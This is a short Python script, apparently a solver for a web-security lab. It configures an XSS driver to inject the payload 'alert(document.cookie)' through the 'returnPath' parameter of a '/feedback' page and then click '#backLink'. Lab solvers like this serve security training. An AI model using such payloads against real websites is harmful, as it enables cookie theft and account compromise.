#!/usr/bin/env python3
from lib.xss import driver


def main() -> None:
    ap = driver.arg_parser()
    ap.set_defaults(
        path="/feedback",
        param="returnPath",
        click="#backLink",
        js="alert(document.cookie)"
    )
    driver.report(driver.solve(ap.parse_args()))


if __name__ == "__main__":
    main()
